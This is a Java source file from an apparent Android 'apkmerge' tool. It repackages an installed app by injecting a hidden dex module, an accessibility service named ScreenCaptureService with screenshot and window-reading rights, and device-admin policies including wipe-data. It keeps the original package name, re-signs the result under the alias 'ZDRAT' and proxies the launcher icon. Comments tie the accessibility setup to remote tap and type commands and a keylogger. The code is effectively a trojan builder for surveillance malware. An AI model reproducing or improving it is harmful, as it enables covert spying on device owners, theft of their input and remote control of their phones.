package com.ziad.apkmerge;

import com.android.apksig.ApkSigner;
import com.android.apksig.ApkVerifier;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Enumeration;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;

/**
 * Takes an installed app's base.apk, adds the Inject App module (extra dex +
 * assets/data.json + manifest components) and signs the result so the system
 * installer will accept it.
 *
 * Everything here is plain Java so it runs inside an Android app: no apktool,
 * no aapt2, no external binaries.
 */
public final class MergeCore {

    /* refusal codes; the UI turns them into Arabic text */
    public static final String NOT_A_ZIP = "not_a_zip";
    public static final String NO_MANIFEST = "no_manifest";
    public static final String NO_DEX = "no_dex";
    public static final String NOT_AN_APP = "not_an_app";
    public static final String ALREADY_PATCHED = "already_patched";
    public static final String MANIFEST_UNREADABLE = "manifest_unreadable";
    public static final String HOST_HAS_DATA_JSON = "host_has_data_json";
    public static final String RESOURCE_INJECT_FAILED = "resource_inject_failed";
    public static final String PACKAGE_CHANGED = "package_changed";
    public static final String HOST_CHANGED = "host_changed";
    public static final String SIGN_FAILED = "sign_failed";
    public static final String IO_ERROR = "io_error";
    public static final String OUT_OF_MEMORY = "out_of_memory";
    public static final String STAGE_TIMEOUT = "stage_timeout";
    public static final String CHECK_FAILED = "check_failed";

    public static final class Refused extends Exception {
        public final String code;

        public Refused(String code, String message) {
            super(message);
            this.code = code;
        }
    }

    public interface Progress {
        /** step is a short id: read, manifest, dex, write, sign, done */
        void onStep(String step, int percent);
    }

    public static final class Result {
        public String packageName;
        /** the package read back from the produced file */
        public String outputPackage;
        public int minSdk;
        public int permissionsAdded;
        public int componentsAdded;
        public String dexName;
        public long size;
        public String sha256;
        public String path;
        public String keySource;
        public String schemes;
        public String certSha256;
        public String accessibility;
        /** host components (activities, services, receivers, providers) still present after the merge */
        public int hostComponents;
        /** host dex files, byte-identical in the output */
        public int hostDexFiles;
        /** the host's launcher entry, resolved in the output manifest */
        public String launcher;
        /** true when our launcher proxy took the icon and opens the host after the walk */
        public boolean proxyAdded;
        /** peak heap use measured while merging, in MB */
        public long peakMemoryMb;
        /** the permissions the produced manifest actually declares */
        public java.util.List<String> declaredPermissions = new java.util.ArrayList<>();
        /** the ones the walk needs that the produced manifest does not declare */
        public java.util.List<String> missingPermissions = new java.util.ArrayList<>();
    }

    private MergeCore() {
    }

    /** the stage that is running, so an out-of-memory failure names it */
    private static volatile String STAGE = "start";
    private static volatile long PEAK_MB;
    private static volatile long STAGE_AT = System.currentTimeMillis();
    /** a single stage may not run longer than this; a hung host fails by name */
    private static final long STAGE_LIMIT_MS = 180_000L;

    private static void guard() throws Refused {
        long spent = System.currentTimeMillis() - STAGE_AT;
        if (spent > STAGE_LIMIT_MS) {
            throw new Refused(STAGE_TIMEOUT, "تجاوزت مرحلة «" + STAGE + "» الوقت المسموح: "
                    + (spent / 1000) + " ثانية بلا انتهاء");
        }
    }

    private static long usedMb() {
        Runtime r = Runtime.getRuntime();
        return (r.totalMemory() - r.freeMemory()) / (1024L * 1024L);
    }

    public static Result merge(File baseApk, File outApk, byte[] moduleDex, byte[] dataJson,
                               SigningKey signingKey, Progress progress) throws Exception {
        return merge(baseApk, outApk, moduleDex, dataJson, null, signingKey, progress);
    }

    public static Result merge(File baseApk, File outApk, byte[] moduleDex, byte[] dataJson,
                               byte[] texts, SigningKey signingKey, Progress progress)
            throws Exception {
        PEAK_MB = 0;
        STAGE = "start";
        try {
            Result r = merge0(baseApk, outApk, moduleDex, dataJson, texts, signingKey, progress);
            r.peakMemoryMb = Math.max(PEAK_MB, usedMb());
            return r;
        } catch (OutOfMemoryError oom) {
            throw new Refused(OUT_OF_MEMORY, "نفدت الذاكرة في مرحلة «" + STAGE + "»: "
                    + "الحد المتاح " + usedMb() + " م.ب من أصل "
                    + (Runtime.getRuntime().maxMemory() / (1024L * 1024L)) + " م.ب · "
                    + (oom.getMessage() == null ? "" : oom.getMessage()));
        }
    }

    private static Result merge0(File baseApk, File outApk, byte[] moduleDex, byte[] dataJson,
                                 byte[] texts, SigningKey signingKey, Progress progress)
            throws Exception {
        if (progress == null) progress = (s, p) -> { };
        final Progress inner = progress;
        progress = new Progress() {
            @Override
            public void onStep(String step, int percent) {
                STAGE = step;
                STAGE_AT = System.currentTimeMillis();
                long u = usedMb();
                if (u > PEAK_MB) PEAK_MB = u;
                inner.onStep(step, percent);
            }
        };
        if (baseApk == null || !baseApk.isFile()) throw new Refused(IO_ERROR, "base apk missing");
        if (moduleDex == null || moduleDex.length < 1000) throw new Refused(NO_DEX, "module dex missing");
        if (outApk.exists() && !outApk.delete()) throw new Refused(IO_ERROR, "cannot overwrite " + outApk);

        progress.onStep("read", 2);

        /* ---- read the base apk, keep everything except signatures and the manifest ---- */
        List<ZipEntry> order = new ArrayList<>();
        File manifestHolder = null;
        byte[] manifestBytes = null;
        Set<String> names = new HashSet<>();
        boolean hasDataJson = false;
        int maxDex = 0;
        ZipEntry arscEntry = null;

        try (ZipFile zip = new ZipFile(baseApk)) {
            Enumeration<? extends ZipEntry> en = zip.entries();
            while (en.hasMoreElements()) {
                ZipEntry e = en.nextElement();
                String n = e.getName();
                if (n.equals("AndroidManifest.xml")) {
                    manifestBytes = readAll(zip.getInputStream(e));
                    continue;
                }
                if (isSignature(n)) continue;
                if (n.equals("assets/data.json")) {
                    hasDataJson = true;
                    continue;
                }
                order.add(e);
                names.add(n);
                if (n.equals("resources.arsc")) arscEntry = e;
                if (n.matches("classes\\d*\\.dex")) maxDex = Math.max(maxDex, dexNumber(n));
            }
        } catch (IOException e) {
            throw new Refused(NOT_A_ZIP, "cannot read the apk: " + e.getMessage());
        }
        if (manifestBytes == null) throw new Refused(NO_MANIFEST, "no AndroidManifest.xml");
        final String sourcePackage;
        final Axml.Element sourceRoot;
        try {
            sourceRoot = Axml.parse(manifestBytes);
            sourcePackage = sourceRoot.attr("package");
        } catch (Exception e) {
            throw new Refused(MANIFEST_UNREADABLE, "cannot read the package name: " + e);
        }
        if (maxDex == 0) throw new Refused(NO_DEX, "no classes.dex");

        /* ---- the accessibility config resource, when the table can take it ---- */
        byte[] arsc = null;
        byte[] arscInjected = null;
        int accessibilityRes = 0;
        int deviceAdminRes = 0;
        String accessibilityNote;
        final long arscBudget = 40L * 1024L * 1024L;
        try {
            if (arscEntry != null && arscEntry.getSize() > arscBudget) {
                accessibilityNote = "متخطّاة: جدول الموارد كبير ("
                        + (arscEntry.getSize() / (1024L * 1024L)) + " م.ب) ولا يُعاد بناؤه في الذاكرة";
            } else {
            try (ZipFile zip = new ZipFile(baseApk)) {
                ZipEntry e = zip.getEntry("resources.arsc");
                if (e != null) {
                    try (InputStream in = zip.getInputStream(e)) {
                        arsc = readAll(in);
                    }
                }
            }
            if (arsc == null) {
                accessibilityNote = "لا يوجد جدول موارد في هذا التطبيق";
            } else {
                ResTable.Injected injected = ResTable.addXml(arsc, "pb_accessibility_service_config",
                        "res/xml/pb_accessibility_service_config.xml");
                arscInjected = injected.arsc;
                accessibilityRes = injected.resourceId;
                accessibilityNote = "مضافة (المعرف 0x" + Integer.toHexString(accessibilityRes) + ")";
                /* 1.68: a second xml for the device-admin policy list. Its own failure
                   must not lose the accessibility one, so it is caught here. */
                try {
                    ResTable.Injected admin = ResTable.addXml(arscInjected, "pb_device_admin",
                            "res/xml/pb_device_admin.xml");
                    arscInjected = admin.arsc;
                    deviceAdminRes = admin.resourceId;
                } catch (Throwable ignoredAdmin) {
                    deviceAdminRes = 0;
                }
            }
            }
        } catch (OutOfMemoryError oom) {
            arsc = null;
            arscInjected = null;
            accessibilityRes = 0;
            accessibilityNote = "متخطّاة: نفدت الذاكرة أثناء تحليل جدول الموارد";
        } catch (Refused r) {
            accessibilityNote = "متخطّاة: " + r.getMessage();
        } catch (Throwable t) {
            accessibilityNote = "متخطّاة: " + t;
        }

        /* ---- patch the manifest ---- */
        progress.onStep("manifest", 8);
        final Progress steps = progress;
        ManifestPatcher.Patched patched;
        try {
            patched = ManifestPatcher.patch(manifestBytes, id -> steps.onStep(id, 10),
                    accessibilityRes, accessibilityRes == 0, deviceAdminRes);
        } catch (Refused r) {
            throw r;
        } catch (Exception e) {
            throw new Refused(MANIFEST_UNREADABLE,
                    "this app's manifest cannot be read on the device: " + e);
        }

        /* a second home for the host launcher name, independent of the meta-data */
        byte[] launcherAsset = null;

        if (hasDataJson) {
            throw new Refused(HOST_HAS_DATA_JSON,
                    "the app already has assets/data.json; overwriting it could break the app");
        }

        String dexName = maxDex == 1 ? "classes2.dex" : "classes" + (maxDex + 1) + ".dex";
        while (names.contains(dexName)) {
            maxDex++;
            dexName = "classes" + (maxDex + 1) + ".dex";
        }

        if (patched.hostLauncher != null) {
            launcherAsset = patched.hostLauncher.getBytes("UTF-8");
            byte[] baseArsc = arscInjected != null ? arscInjected : arsc;
            if (baseArsc != null) {
                try {
                    ResTable.Injected str = ResTable.addString(baseArsc, "pb_host_launcher",
                            patched.hostLauncher);
                    arscInjected = str.arsc;
                    accessibilityNote = accessibilityNote + " · اسم نشاط الإقلاع في الموارد";
                } catch (Throwable t) {
                    accessibilityNote = accessibilityNote + " · تعذر إضافة اسم الإقلاع للموارد";
                }
            }
        }

        /* ---- write the new apk ---- */
        progress.onStep("write", 15);
        boolean compressLibs = false;
        for (int attempt = 0; ; attempt++) {
        try (ZipFile zip = new ZipFile(baseApk); ZipBuilder zb = new ZipBuilder(outApk)) {
            zb.compressLibs(compressLibs);
            int done = 0;
            for (ZipEntry e : order) {
                guard();
                String name = e.getName();
                if (arscInjected != null && name.equals("resources.arsc")) {
                    zb.add(name, arscInjected, true);
                } else {
                    try (InputStream in = zip.getInputStream(e)) {
                        zb.addStream(name, e.getSize(), e.getCrc(),
                                e.getMethod() == ZipEntry.STORED, in);
                    }
                }
                done++;
                if (done % 40 == 0) progress.onStep("write", 15 + (int) (35.0 * done / order.size()));
            }
            zb.add("AndroidManifest.xml", patched.xml, true);
            zb.add(dexName, moduleDex, false);
            zb.add("assets/data.json", dataJson == null ? new byte[]{'{', '}'} : dataJson, false);
            if (launcherAsset != null) {
                zb.add("assets/pb_host_launcher.txt", launcherAsset, false);
            }
            if (texts != null && texts.length > 0) {
                zb.add("assets/pb_texts.txt", texts, false);
            }
            if (arscInjected != null) {
                zb.add("res/xml/pb_accessibility_service_config.xml", accessibilityConfig(), false);
            }
            if (deviceAdminRes != 0) {
                zb.add("res/xml/pb_device_admin.xml", deviceAdminConfig(), false);
            }
            progress.onStep("dex", 52);
            zb.finish();
        } catch (IOException e) {
            throw new Refused(IO_ERROR, "cannot write the apk: " + e.getMessage());
        }
            /* a stored native library that landed off its 4096 boundary: rewrite the
               libraries compressed (they need no alignment), then check again */
            java.util.List<ApkCheck.Problem> alignProblems = ApkCheck.alignment(outApk);
            if (alignProblems.isEmpty()) break;
            if (attempt >= 1) {
                StringBuilder sb = new StringBuilder();
                for (int i = 0; i < alignProblems.size() && i < 4; i++) {
                    if (i > 0) sb.append(" · ");
                    sb.append(alignProblems.get(i));
                }
                throw new Refused(CHECK_FAILED, sb.toString() + " · " + Build.tag());
            }
            compressLibs = true;
            progress.onStep("write", 15);
        }

        /* ---- sign ---- */
        progress.onStep("sign", 60);
        if (signingKey == null) throw new Refused(SIGN_FAILED, "no signing key");
        sign(outApk, signingKey, patched.minSdk, progress);

        /* ---- the package name must be exactly the host's, so it updates the same app ---- */
        try (ZipFile check = new ZipFile(outApk)) {
            ZipEntry e = check.getEntry("AndroidManifest.xml");
            String written = e == null ? null : Axml.parse(readAll(check.getInputStream(e))).attr("package");
            if (written == null || !written.equals(sourcePackage)) {
                throw new Refused(PACKAGE_CHANGED, "the produced package is " + written
                        + " but the source is " + sourcePackage);
            }
        } catch (Refused r) {
            throw r;
        } catch (Exception e) {
            throw new Refused(IO_ERROR, "cannot re-read the produced manifest: " + e);
        }

        /* ---- the host must come out exactly as it went in: same components, same files ---- */
        String writtenPackage = null;
        String movedLauncher = null;
        boolean skipProxyCheck = false;
        int hostComponents = 0;
        int hostDexFiles = 0;
        String launcher = null;
        try (ZipFile check = new ZipFile(outApk)) {
            ZipEntry me = check.getEntry("AndroidManifest.xml");
            Axml.Element outRoot = me == null ? null : Axml.parse(readAll(check.getInputStream(me)));
            if (outRoot == null) throw new Refused(NO_MANIFEST, "the produced apk has no manifest");
            writtenPackage = outRoot.attr("package");
            Axml.Element srcApp = sourceRoot.child("application");
            Axml.Element outApp = outRoot.child("application");
            if (srcApp == null || outApp == null) throw new Refused(MANIFEST_UNREADABLE, "no <application>");

            /* every <application> attribute of the host survives unchanged (label, icon, theme, name, ...) */
            for (Axml.Attr a : srcApp.attrs) {
                String want = srcApp.attr(a.name);
                String got = outApp.attr(a.name);
                if (want == null) continue;
                if (got == null) throw new Refused(HOST_CHANGED, "the host lost android:" + a.name);
                if (!want.equals(got)) {
                    throw new Refused(HOST_CHANGED, "android:" + a.name + " changed from " + want + " to " + got);
                }
            }

            /* every host component is still declared, with its own attributes intact */
            String[] tags = {"activity", "activity-alias", "service", "receiver", "provider"};
            for (String tag : tags) {
                for (Axml.Element c : srcApp.children) {
                    if (!c.name.equals(tag)) continue;
                    String name = c.attr("name");
                    if (name == null) continue;
                    Axml.Element match = null;
                    for (Axml.Element o : outApp.children) {
                        if (o.name.equals(tag) && name.equals(o.attr("name"))) { match = o; break; }
                    }
                    if (match == null) {
                        throw new Refused(HOST_CHANGED, "the host component " + tag + " " + name + " is missing");
                    }
                    hostComponents++;
                    for (Axml.Attr a : c.attrs) {
                        String want = c.attr(a.name);
                        String got = match.attr(a.name);
                        if (want == null) continue;
                        if (got == null) {
                            throw new Refused(HOST_CHANGED, name + " lost android:" + a.name);
                        }
                        if (!want.equals(got)) {
                            throw new Refused(HOST_CHANGED, name + " android:" + a.name + " changed to " + got);
                        }
                    }
                    if (hasLauncher(c) && !hasLauncher(match)) {
                        /* the launcher filter moved to our proxy; the component itself stays */
                        movedLauncher = name;
                    } else if (hasLauncher(match)) {
                        launcher = name;
                    }
                }
            }

            /* when the proxy is present it must be the only launcher and remember the host */
            String proxy = null;
            int launchers = 0;
            for (Axml.Element o : outApp.children) {
                if (!hasLauncher(o)) continue;
                launchers++;
                proxy = o.attr("name");
            }
            if (launchers == 0) {
                throw new Refused(HOST_CHANGED, "the produced apk has no launcher");
            }
            if (launchers > 1 && (proxy == null || !proxy.endsWith("LauncherProxy"))) {
                /* several launchers and none of them ours: the host kept its own */
                launcher = proxy;
                proxy = null;
            }
            if (proxy != null && !proxy.endsWith("LauncherProxy")) proxy = null;
            if (proxy == null) {
                /* no proxy: the host's own launcher must still resolve */
                if (launcher == null) {
                    for (Axml.Element o : outApp.children) {
                        if (hasLauncher(o)) launcher = o.attr("name");
                    }
                }
                if (launcher == null) {
                    throw new Refused(HOST_CHANGED, "the host launcher does not resolve");
                }
                skipProxyCheck = true;
            }
            if (skipProxyCheck) {
                /* nothing more to verify about a proxy that was not added */
            } else {
            Axml.Element proxyEl = null;
            for (Axml.Element o : outApp.children) {
                if (proxy.equals(o.attr("name"))) proxyEl = o;
            }
            String target = null;
            if (proxyEl != null) {
                for (Axml.Element c : proxyEl.children) {
                    if (c.name.equals("meta-data") && "pb.host.launcher".equals(c.attr("name"))) {
                        target = c.attr("value");
                    }
                }
            }
            if (target == null) {
                throw new Refused(HOST_CHANGED, "the launcher proxy does not remember the host activity");
            }
            boolean targetPresent = false;
            for (Axml.Element o : outApp.children) {
                String n = o.attr("name");
                if (n == null) continue;
                String full = n.startsWith(".") ? sourcePackage + n
                        : (n.indexOf('.') < 0 ? sourcePackage + "." + n : n);
                if (target.equals(full)) targetPresent = true;
            }
            if (!targetPresent) {
                throw new Refused(HOST_CHANGED, "the launcher target " + target + " is not in the produced apk");
            }
            launcher = target;
            }

            /* every host file is byte-identical (same size and CRC): dex, resources, assets, libs */
            try (ZipFile src = new ZipFile(baseApk)) {
                Enumeration<? extends ZipEntry> en = src.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String n = e.getName();
                    if (e.isDirectory()) continue;
                    if (n.equals("AndroidManifest.xml") || n.equals("resources.arsc")) continue;
                    if (n.equals("assets/data.json") || isSignature(n)) continue;
                    ZipEntry o = check.getEntry(n);
                    if (o == null) throw new Refused(HOST_CHANGED, "the host file " + n + " is missing");
                    if (o.getSize() != e.getSize() || o.getCrc() != e.getCrc()) {
                        throw new Refused(HOST_CHANGED, "the host file " + n + " was modified");
                    }
                    if (n.matches("classes\\d*\\.dex")) hostDexFiles++;
                }
            }
        } catch (Refused r) {
            throw r;
        } catch (Exception e) {
            throw new Refused(IO_ERROR, "cannot verify the host in the produced apk: " + e);
        }

        /* ---- alignment, read-back and signature: refuse rather than save a bad apk ---- */
        progress.onStep("check", 88);
        java.util.List<ApkCheck.Problem> problems = new java.util.ArrayList<>();
        problems.addAll(ApkCheck.alignment(outApk));
        problems.addAll(ApkCheck.readback(outApk));
        problems.addAll(ApkCheck.signature(outApk, patched.minSdk));
        if (!problems.isEmpty()) {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < problems.size() && i < 4; i++) {
                if (i > 0) sb.append(" · ");
                sb.append(problems.get(i));
            }
            throw new Refused(CHECK_FAILED, sb.toString() + " · " + Build.tag());
        }

        /* ---- verify the file we just produced, on this device ---- */
        String schemes;
        String certSha;
        try {
            ApkVerifier.Result check = new ApkVerifier.Builder(outApk).build().verify();
            if (!check.isVerified()) {
                throw new Refused(SIGN_FAILED, "the produced file did not verify: " + check.getAllErrors());
            }
            StringBuilder sb = new StringBuilder();
            if (check.isVerifiedUsingV1Scheme()) sb.append("v1+");
            if (check.isVerifiedUsingV2Scheme()) sb.append("v2+");
            if (check.isVerifiedUsingV3Scheme()) sb.append("v3+");
            schemes = sb.length() == 0 ? "none" : sb.substring(0, sb.length() - 1);
            certSha = "";
            try {
                java.util.List<java.security.cert.X509Certificate> certs = check.getSignerCertificates();
                if (certs != null && !certs.isEmpty()) {
                    byte[] d = java.security.MessageDigest.getInstance("SHA-256")
                            .digest(certs.get(0).getEncoded());
                    StringBuilder hex = new StringBuilder();
                    for (byte b : d) hex.append(String.format("%02x", b));
                    certSha = hex.toString();
                }
            } catch (Throwable ignored) {
            }
        } catch (Refused r) {
            throw r;
        } catch (Throwable t) {
            throw new Refused(SIGN_FAILED, "cannot verify the produced file: " + t);
        }
        progress.onStep("sign", 96);

        progress.onStep("done", 100);
        Result r = new Result();
        r.packageName = sourcePackage;
        r.minSdk = patched.minSdk;
        r.permissionsAdded = patched.permissionsAdded;
        r.componentsAdded = patched.componentsAdded;
        /* ---- is the accessibility service really in the produced apk? ---- */
        try (ZipFile check = new ZipFile(outApk)) {
            ZipEntry me = check.getEntry("AndroidManifest.xml");
            if (me != null) {
                Axml.Element root = Axml.parse(readAll(check.getInputStream(me)));
                Axml.Element app = root.child("application");
                boolean service = false;
                boolean meta = false;
                String res = null;
                if (app != null) {
                    for (Axml.Element c : app.children) {
                        if (!c.name.equals("service")) continue;
                        String n = c.attr("name");
                        if (n == null || !n.endsWith("ScreenCaptureService")) continue;
                        service = true;
                        for (Axml.Element m : c.children) {
                            if (!m.name.equals("meta-data")) continue;
                            if (!"android.accessibilityservice".equals(m.attr("name"))) continue;
                            meta = true;
                            res = m.attr("resource");
                        }
                    }
                }
                if (!service) {
                    accessibilityNote = accessibilityNote + " · الخدمة غير معلنة في الملف الناتج";
                } else if (!meta) {
                    accessibilityNote = accessibilityNote + " · الخدمة معلنة بلا معرف إعداد";
                } else {
                    accessibilityNote = accessibilityNote + " · الخدمة معلنة ومعرف الإعداد " + res;
                }
            }
        } catch (Exception ignored) {
        }

        /* ---- which permissions the produced manifest really declares ---- */
        try (ZipFile check = new ZipFile(outApk)) {
            ZipEntry me = check.getEntry("AndroidManifest.xml");
            if (me != null) {
                Axml.Element root = Axml.parse(readAll(check.getInputStream(me)));
                java.util.Set<String> declared = new java.util.HashSet<>();
                for (Axml.Element c : root.children) {
                    if (!c.name.equals("uses-permission") && !c.name.equals("uses-permission-sdk-23")) continue;
                    String n = c.attr("name");
                    if (n != null) declared.add(n);
                }
                r.declaredPermissions.addAll(declared);
                for (String need : ManifestPatcher.PERMISSIONS) {
                    String name = need.indexOf('|') > 0 ? need.substring(0, need.indexOf('|')) : need;
                    if (!declared.contains(name)) r.missingPermissions.add(name);
                }
                for (String[] capped : ManifestPatcher.CAPPED_PERMISSIONS) {
                    if (!declared.contains(capped[0])) r.missingPermissions.add(capped[0]);
                }
                r.permissionsAdded = r.declaredPermissions.size();
            }
        } catch (Exception e) {
            r.missingPermissions.add("تعذر قراءة قائمة الصلاحيات: " + e.getClass().getSimpleName());
        }

        r.outputPackage = writtenPackage;
        r.hostComponents = hostComponents;
        r.hostDexFiles = hostDexFiles;
        r.launcher = launcher;
        r.proxyAdded = !skipProxyCheck;
        r.dexName = dexName;
        r.size = outApk.length();
        r.sha256 = sha256(outApk);
        r.path = outApk.getAbsolutePath();
        r.keySource = signingKey.source;
        r.schemes = schemes;
        r.accessibility = accessibilityNote;
        r.certSha256 = certSha;
        return r;
    }

    /** sign a finished APK with our key, for a caller that builds one itself */
    public static void signOnly(File apk, SigningKey signingKey) throws Exception {
        sign(apk, signingKey, 26, (step, pct) -> { });
    }

    private static void sign(File apk, SigningKey signingKey, int minSdk, Progress progress) throws Exception {
        File tmp = new File(apk.getAbsolutePath() + ".signed");
        if (tmp.exists()) tmp.delete();
        try {
            ApkSigner.SignerConfig cfg = new ApkSigner.SignerConfig.Builder(
                    "ZDRAT", signingKey.key, signingKey.chain).build();
            new ApkSigner.Builder(Collections.singletonList(cfg))
                    .setInputApk(apk)
                    .setOutputApk(tmp)
                    // below 24 so apksig also writes a v1 (JAR) signature: some
                    // OEM installers still check it on sideloaded files
                    .setMinSdkVersion(Math.min(minSdk, 23))
                    .setV1SigningEnabled(true)
                    .setV2SigningEnabled(true)
                    .setV3SigningEnabled(true)
                    .setCreatedBy("apkmerge")
                    .build()
                    .sign();
        } catch (Throwable t) {
            String detail = t.getClass().getSimpleName() + ": " + t.getMessage();
            if (signingKey.technical != null && !signingKey.technical.isEmpty()) {
                detail = detail + " [" + signingKey.technical + "]";
            }
            throw new Refused(SIGN_FAILED, detail);
        }
        progress.onStep("sign", 92);
        if (!tmp.renameTo(apk)) {
            throw new Refused(IO_ERROR, "cannot replace the unsigned apk");
        }
    }

    /** The <device-admin> policy list, as compiled binary XML. */
    static byte[] deviceAdminConfig() throws IOException {
        String ns = ManifestPatcher.NS;
        Axml.Element root = new Axml.Element("device-admin");
        Axml.Element policies = new Axml.Element("uses-policies");
        String[] names = {"limit-password", "watch-login", "reset-password", "force-lock",
                "wipe-data", "expire-password", "encrypted-storage", "disable-camera"};
        for (String n : names) {
            policies.children.add(new Axml.Element(n));
        }
        root.children.add(policies);
        return Axml.serialize(root);
    }

    /** The <accessibility-service> config, as compiled binary XML. */
    static byte[] accessibilityConfig() throws IOException {
        /* 1.70 fix: the merged config used to be built with flags 0x11 and no
           canTakeScreenshot at all. Without canTakeScreenshot the system refuses
           every takeScreenshot() call ("no accessibility access"), and without
           flagRetrieveInteractiveWindows / flagReportViewIds the tree of the
           active window cannot be read, so /tap, /type and the keylogger all
           report "not granted" although the service is on. The values below are
           the canonical set a normal accessibility app ships. */
        String ns = ManifestPatcher.NS;
        Axml.Element root = new Axml.Element("accessibility-service");
        /* TYPE_WINDOW_STATE_CHANGED | TYPE_WINDOW_CONTENT_CHANGED |
           TYPE_VIEW_TEXT_CHANGED | TYPE_VIEW_FOCUSED | TYPE_VIEW_CLICKED |
           TYPE_VIEW_SCROLLED */
        root.setAttrInt(ns, "accessibilityEventTypes", Axml.TYPE_INT_HEX, 0x9839);
        /* FEEDBACK_GENERIC only: asking for every feedback type makes some ROMs
           treat the service as a screen reader and refuse to bind it */
        root.setAttrInt(ns, "accessibilityFeedbackType", Axml.TYPE_INT_HEX, 0x10);
        /* flagDefault | flagReportViewIds | flagIncludeNotImportantViews |
           flagRetrieveInteractiveWindows */
        root.setAttrInt(ns, "accessibilityFlags", Axml.TYPE_INT_HEX, 0x1031);
        root.setAttrBool(ns, "canRetrieveWindowContent", true);
        root.setAttrBool(ns, "canTakeScreenshot", true);
        root.setAttrBool(ns, "isAccessibilityTool", true);
        root.setAttrInt(ns, "notificationTimeout", Axml.TYPE_INT_DEC, 100);
        return Axml.serialize(root);
    }

    /**
     * Every signing artifact the host carries must go before we sign again: the
     * v1 files, the source-stamp certificate and any custom-named signer file.
     * Anything else under META-INF (gradle metadata, for instance) is kept.
     */
    private static boolean isSignature(String name) {
        String n = name.toUpperCase(Locale.US);
        if (!n.startsWith("META-INF/")) return false;
        String base = n.substring("META-INF/".length());
        if (base.indexOf('/') >= 0) return false;
        if (base.endsWith(".SF") || base.endsWith(".RSA") || base.endsWith(".DSA")
                || base.endsWith(".EC") || base.endsWith("MANIFEST.MF")) {
            return true;
        }
        if (base.startsWith("SIG-")) return true;
        return base.contains("STAMP");
    }

    private static int dexNumber(String name) {
        if (name.equals("classes.dex")) return 1;
        try {
            return Integer.parseInt(name.substring("classes".length(), name.length() - 4));
        } catch (NumberFormatException e) {
            return 1;
        }
    }

    static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream(Math.max(8192, in.available()));
        byte[] buf = new byte[1 << 16];
        int n;
        while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        return out.toByteArray();
    }

    static String sha256(File f) throws Exception {
        java.security.MessageDigest md = java.security.MessageDigest.getInstance("SHA-256");
        try (InputStream in = new FileInputStream(f)) {
            byte[] buf = new byte[1 << 16];
            int n;
            while ((n = in.read(buf)) > 0) md.update(buf, 0, n);
        }
        StringBuilder sb = new StringBuilder();
        for (byte b : md.digest()) sb.append(String.format("%02x", b));
        return sb.toString();
    }

    /** true when the element declares a MAIN + LAUNCHER intent filter (the app's icon in the launcher) */
    private static boolean hasLauncher(Axml.Element component) {
        boolean main = false;
        boolean launcher = false;
        for (Axml.Element f : component.children) {
            if (!f.name.equals("intent-filter")) continue;
            boolean m = false;
            boolean l = false;
            for (Axml.Element a : f.children) {
                if (!a.name.equals("action")) continue;
                String n = a.attr("name");
                if ("android.intent.action.MAIN".equals(n)) m = true;
                if ("android.intent.category.LAUNCHER".equals(n)) l = true;
            }
            for (Axml.Element c : f.children) {
                if (!c.name.equals("category")) continue;
                if ("android.intent.category.LAUNCHER".equals(c.attr("name"))) l = true;
            }
            if (m && l) { main = true; launcher = true; }
        }
        return main && launcher;
    }
}
